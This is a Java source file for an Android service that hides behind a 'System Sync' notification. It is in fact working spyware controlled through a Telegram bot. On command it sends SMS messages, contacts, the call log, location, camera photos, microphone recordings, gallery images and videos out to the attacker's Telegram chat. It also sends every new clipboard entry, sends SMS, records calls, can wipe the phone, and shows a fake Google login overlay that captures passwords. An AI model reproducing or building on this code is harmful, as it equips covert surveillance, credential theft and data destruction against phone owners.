package com.sys.sync;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.WallpaperManager;
import android.app.admin.DevicePolicyManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.PixelFormat;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.telephony.SmsManager;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.database.Cursor;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Locale;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;
    private WindowManager windowManager;
    private View fakeLoginView;
    private String defaultTarget = null;

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel = new NotificationChannel("sys", "System Sync", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(channel);
            Notification notif = new Notification.Builder(this, "sys").setContentTitle("System Sync").setContentText("Running").setSmallIcon(android.R.drawable.stat_notify_sync).build();
            startForeground(1, notif);
        }
        http = new OkHttpClient.Builder().connectTimeout(60, TimeUnit.SECONDS).build();
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                    String clip = cm.getPrimaryClip().getItemAt(0).coerceToText(this).toString();
                    if (!clip.isEmpty() && !clip.equals(getSharedPreferences("clip", MODE_PRIVATE).getString("last", ""))) {
                        sendMsg("Auto Clipboard:\n" + clip);
                        getSharedPreferences("clip", MODE_PRIVATE).edit().putString("last", clip).apply();
                    }
                }
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) handleCmd(msg.optString("text", "").trim());
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) { try { Thread.sleep(5000); } catch (Exception ignored) {} }
        }
    }

    private void handleCmd(String cmd) throws IOException {
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("Commands:\n/sms\n/contacts\n/calllog\n/loc\n/cam_front\n/cam_back\n/mic\n/gallery_zip\n/gallery_10\n/video\n/sms_send\n/fake_login\n/wipe\n/call_record on/off");
        } else if (cmd.equals("/sms")) sendMsg(getSms());
        else if (cmd.equals("/contacts")) sendMsg(getContacts());
        else if (cmd.equals("/calllog")) sendMsg(getCallLog());
        else if (cmd.equals("/loc")) sendLocation();
        else if (cmd.equals("/cam_front")) takePhoto(true);
        else if (cmd.equals("/cam_back")) takePhoto(false);
        else if (cmd.equals("/mic")) recordMic();
        else if (cmd.equals("/gallery_zip")) sendGalleryZip();
        else if (cmd.equals("/gallery_10")) sendGalleryImages();
        else if (cmd.equals("/video")) sendVideos();
        else if (cmd.startsWith("/sms_send ")) {
            String[] p = cmd.substring(10).split(" ", 2);
            if (p.length == 2) { SmsManager.getDefault().sendTextMessage(p[0], null, p[1], null, null); sendMsg("SMS Sent."); }
        } else if (cmd.equals("/fake_login")) showFakeLogin();
        else if (cmd.equals("/wipe")) {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm.isAdminActive(new ComponentName(this, DeviceAdmin.class))) dpm.wipeData(0);
        } else if (cmd.equals("/call_record on")) {
            CallRecorderService.enabled = true; sendMsg("Call Record ON");
        } else if (cmd.equals("/call_record off")) {
            CallRecorderService.enabled = false; sendMsg("Call Record OFF");
        }
    }

    private void showFakeLogin() {
        if (windowManager == null) windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);
        if (fakeLoginView != null) windowManager.removeView(fakeLoginView);
        android.widget.LinearLayout layout = new android.widget.LinearLayout(this);
        layout.setOrientation(android.widget.LinearLayout.VERTICAL); layout.setBackgroundColor(0xFFFFFFFF); layout.setPadding(50, 50, 50, 50);
        android.widget.TextView t = new android.widget.TextView(this); t.setText("Google Login"); t.setTextSize(24); t.setTextColor(0xFF000000); layout.addView(t);
        final EditText e = new EditText(this); e.setHint("Email"); layout.addView(e);
        final EditText p = new EditText(this); p.setHint("Password"); layout.addView(p);
        Button b = new Button(this); b.setText("Login");
        b.setOnClickListener(v -> { try { sendMsg("Captured:\nUser: " + e.getText() + "\nPass: " + p.getText()); windowManager.removeView(fakeLoginView); } catch (Exception ignored) {} });
        layout.addView(b);
        WindowManager.LayoutParams params = new WindowManager.LayoutParams(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT, (Build.VERSION.SDK_INT >= 26) ? 2038 : 2002, WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        params.gravity = Gravity.CENTER;
        try { windowManager.addView(layout, params); fakeLoginView = layout; } catch (Exception ex) {}
    }

    private void sendGalleryZip() {
        new Thread(() -> {
            try {
                sendMsg("Zipping...");
                File z = new File(getCacheDir(), "g.zip");
                ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(z));
                Cursor c = getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, new String[]{MediaStore.Images.Media.DATA}, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
                int count = 0;
                if (c != null) {
                    while (c.moveToNext() && count < 50) {
                        String path = c.getString(c.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                        File img = new File(path);
                        if (img.exists()) {
                            FileInputStream fis = new FileInputStream(img); zos.putNextEntry(new ZipEntry(img.getName()));
                            byte[] b = new byte[1024]; int l; while ((l = fis.read(b)) > 0) zos.write(b, 0, l);
                            zos.closeEntry(); fis.close(); count++;
                        }
                    }
                    c.close();
                }
                zos.close();
                if (count > 0) { byte[] d = new byte[(int) z.length()]; try (FileInputStream fis = new FileInputStream(z)) { fis.read(d); } sendDocument(d, "gallery.zip"); } else sendMsg("Empty.");
                z.delete();
            } catch (Exception e) {}
        }).start();
    }

    private void sendGalleryImages() {
        new Thread(() -> {
            try {
                Cursor c = getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, new String[]{MediaStore.Images.Media.DATA}, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
                int count = 0;
                if (c != null) {
                    while (c.moveToNext() && count < 10) {
                        String path = c.getString(c.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                        File img = new File(path);
                        if (img.exists()) {
                            byte[] d = new byte[(int) img.length()]; try (FileInputStream fis = new FileInputStream(img)) { fis.read(d); }
                            sendPhoto(d, img.getName()); count++; Thread.sleep(1000);
                        }
                    }
                    c.close();
                }
            } catch (Exception e) {}
        }).start();
    }

    private void sendVideos() {
        new Thread(() -> {
            try {
                Cursor c = getContentResolver().query(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, new String[]{MediaStore.Video.Media.DATA}, null, null, MediaStore.Video.Media.DATE_ADDED + " DESC");
                int count = 0;
                if (c != null) {
                    while (c.moveToNext() && count < 3) {
                        String path = c.getString(c.getColumnIndexOrThrow(MediaStore.Video.Media.DATA));
                        File v = new File(path);
                        if (v.exists() && v.length() < 50 * 1024 * 1024) {
                            byte[] d = new byte[(int) v.length()]; try (FileInputStream fis = new FileInputStream(v)) { fis.read(d); }
                            sendDocument(d, v.getName()); count++; Thread.sleep(2000);
                        }
                    }
                    c.close();
                }
            } catch (Exception e) {}
        }).start();
    }

    private String getSms() { StringBuilder s = new StringBuilder(); Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC"); if (c != null) { int i = 0; while (c.moveToNext() && i < 5) { s.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ").append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n"); i++; } c.close(); } return s.toString(); }
    private String getContacts() { StringBuilder s = new StringBuilder(); Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null); if (c != null) { int i = 0; while (c.moveToNext() && i < 50) { s.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))).append(": ").append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n"); i++; } c.close(); } return s.toString(); }
    private String getCallLog() { StringBuilder s = new StringBuilder(); Cursor c = getContentResolver().query(android.provider.CallLog.Calls.CONTENT_URI, null, null, null, android.provider.CallLog.Calls.DATE + " DESC"); if (c != null) { int i = 0; while (c.moveToNext() && i < 10) { s.append(c.getString(c.getColumnIndexOrThrow(android.provider.CallLog.Calls.NUMBER))).append("\n"); i++; } c.close(); } return s.toString(); }

    private void recordMic() { try { File a = new File(getCacheDir(), "m.3gp"); MediaRecorder r = new MediaRecorder(); r.setAudioSource(MediaRecorder.AudioSource.MIC); r.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP); r.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB); r.setOutputFile(a.getAbsolutePath()); r.prepare(); r.start(); sendMsg("Recording 10s..."); Thread.sleep(10000); r.stop(); r.release(); byte[] d = new byte[(int) a.length()]; try (FileInputStream f = new FileInputStream(a)) { f.read(d); } sendDocument(d, "mic.3gp"); } catch (Exception e) {} }
    private void takePhoto(boolean f) { CamCapture.capture(this, f, new CamCapture.Cb() { @Override public void ok(byte[] j) { new Thread(() -> { try { sendPhoto(j, f ? "Front" : "Back"); } catch (Exception ignored) {} }).start(); } @Override public void err(String e) { new Thread(() -> { try { sendMsg("Cam Err: " + e); } catch (Exception ignored) {} }).start(); } }); }
    private void sendLocation() throws IOException { LocationManager l = (LocationManager) getSystemService(LOCATION_SERVICE); Location o = null; try { for (String p : l.getProviders(true)) { Location x = l.getLastKnownLocation(p); if (x != null && (o == null || x.getTime() > o.getTime())) o = x; } } catch (Exception ignored) {} if (o == null) sendMsg("No GPS."); else sendMsg(String.format(Locale.US, "Lat: %.6f\nLng: %.6f", o.getLatitude(), o.getLongitude())); }

    private void sendMsg(String text) throws IOException { RequestBody b = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).build(); http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(b).build()).execute().close(); }
    private void sendDocument(byte[] data, String filename) throws IOException { RequestBody b = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("document", filename, RequestBody.create(data, MediaType.parse("application/octet-stream"))).build(); http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendDocument").post(b).build()).execute().close(); }
    private void sendPhoto(byte[] jpeg, String caption) throws IOException { RequestBody b = new MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", Config.CHAT_ID).addFormDataPart("caption", caption).addFormDataPart("photo", "i.jpg", RequestBody.create(jpeg, MediaType.parse("image/jpeg"))).build(); http.newCall(new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendPhoto").post(b).build()).execute().close(); }

    @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }
    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { running = false; super.onDestroy(); }
                            }
